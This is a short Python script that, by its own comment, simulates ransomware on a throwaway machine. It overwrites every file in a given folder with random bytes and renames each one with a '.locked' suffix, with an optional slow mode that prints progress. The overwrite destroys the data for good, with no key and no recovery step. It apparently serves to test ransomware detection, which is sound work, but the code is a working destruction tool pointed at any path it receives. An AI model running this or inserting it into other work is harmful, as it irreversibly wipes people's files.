# Turns the files of a folder to noise and renames them, as ransomware does. For a machine that is thrown away.
import os, sys, time
folder, slow = sys.argv[1], len(sys.argv) > 2
names = sorted(os.listdir(folder)); start = time.time()
for n, name in enumerate(names):
    path = os.path.join(folder, name); size = os.path.getsize(path)
    with open(path, "r+b") as f: f.write(os.urandom(size))
    os.rename(path, path + ".locked")
    if slow: print(n + 1, round(time.time() - start, 1), flush=True); time.sleep(.5)
print("done", len(names))
